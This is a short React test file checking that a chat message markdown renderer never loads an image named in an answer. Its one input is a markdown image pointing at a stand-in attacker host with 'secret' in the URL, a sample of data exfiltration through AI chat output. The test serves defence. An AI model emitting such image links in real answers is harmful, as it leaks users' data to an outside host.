import { render, screen } from "@testing-library/react"
import { describe, expect, it } from "vitest"

import { MessageMarkdown } from "@/features/chat/components/markdown"

describe("MessageMarkdown", () => {
  it("never loads an image an answer names, and keeps its alt text", () => {
    const { container } = render(
      <MessageMarkdown
        content="See ![the chart](https://attacker.example/x.png?q=secret) here."
        sources={[]}
      />
    )

    expect(container.querySelector("img")).toBeNull()
    expect(screen.getByText("[the chart]")).toBeInTheDocument()
  })
})
